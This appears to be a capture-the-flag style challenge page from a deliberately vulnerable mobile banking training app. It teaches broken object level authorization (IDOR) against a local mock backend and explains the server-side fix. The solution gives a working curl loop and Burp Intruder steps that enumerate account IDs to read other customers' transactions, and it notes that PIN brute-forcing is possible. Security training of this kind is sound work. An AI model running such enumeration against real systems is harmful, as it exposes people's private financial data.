# Challenge 13: Broken Object Level Authorization (IDOR)

M3: Insecure Authentication/Authorization | MASVS-AUTH | Intermediate

The bank's CEO also has an account here. Find it and read their transaction history using only your own login. Start the mock backend first, see [Mock backend](../docs/SETUP.md#mock-backend).

<details>
<summary>Hint 1</summary>

Open **History** on the Dashboard while intercepting traffic (same setup as Challenge 3). Which part of the request says whose history you get?

</details>

<details>
<summary>Hint 2</summary>

Account numbers are 8 digits and yours is `88888888`. The server checks that your token is valid. Does it check anything else?

</details>

<details>
<summary>Solution</summary>

1. Set up interception as in [Challenge 3](03-insecure-communication.md), option A: turn on invisible proxying in Burp and run `adb reverse tcp:5000 tcp:8080`.
2. Log out and log in again so the app requests a new token, then open **History**. Burp shows two requests:
   ```
   POST /v1/auth/login
   {"account_id":"88888888","pin":"1234"}

   GET /v1/accounts/88888888/transactions
   Authorization: Bearer eyJhbGciOiJIUzI1NiIs...
   ```
3. Send the `GET` to Repeater and change `88888888` to `88888887`. You get `404 Account not found`, not `403 Forbidden`. The server checked whether that account *exists*, not whether it's *yours*.
4. Enumerate the account numbers nearby. In Intruder, mark the account number as the payload position and use numbers `88888800` to `88888899`. Or with curl:
   ```bash
   TOKEN=eyJhbGciOiJIUzI1NiIs...   # copy it from Burp
   for id in $(seq 88888800 88888899); do
     code=$(curl -s -o /tmp/tx.json -w '%{http_code}' \
       -H "Authorization: Bearer $TOKEN" \
       http://127.0.0.1:5000/v1/accounts/$id/transactions)
     [ "$code" = 200 ] && echo "$id: $(head -c 120 /tmp/tx.json)"
   done
   ```
5. Five accounts answer. `88888801` belongs to **Victoria Hale (CEO)**: a balance of $2,318,440.00, a $250,000 board bonus and a $180,000 transfer to a Cayman trust. The other customers' histories, including gambling debts and a fertility clinic payment, are just as exposed.

</details>

<details>
<summary>Cause and fix</summary>

This is Broken Object Level Authorization (BOLA), often called IDOR. It's the most common serious finding in mobile app pentests. The endpoint checks *authentication* (is the token valid?) but not *authorization* (may this user see this object?). The app only ever asks for your own account, but the server can't rely on that. Anyone can send their own requests.

```python
# backend/server.py
@app.route('/v1/accounts/<account_id>/transactions', methods=['GET'])
@require_token
def get_transactions(account_id):
    account = ACCOUNTS.get(account_id)
    if account is None:
        return jsonify({"status": "error", "message": "Account not found"}), 404
    # Nothing compares account_id to g.claims["sub"].
```

Fix it on the server, for every endpoint that takes an object ID:

```python
def get_transactions(account_id):
    if account_id != g.claims["sub"]:
        return jsonify({"status": "error", "message": "Account not found"}), 404
    ...
```

Return the same response whether the account doesn't exist or isn't yours, so the endpoint can't be used to find valid account numbers. If an endpoint only ever returns the caller's own data, leave the ID out entirely (`GET /v1/me/transactions`) and take it from the token. Random IDs (UUIDs) make guessing harder, but they aren't a fix. IDs leak through links, logs and other endpoints.

**While you're in Burp:** `POST /v1/auth/login` has no rate limit or lockout either. Challenge 1 is about brute-forcing the PIN inside the app, but here the server lets you try all 10,000 PINs for *any* account. Real APIs need per-account lockout or backoff, plus rate limits per IP and per device.

</details>
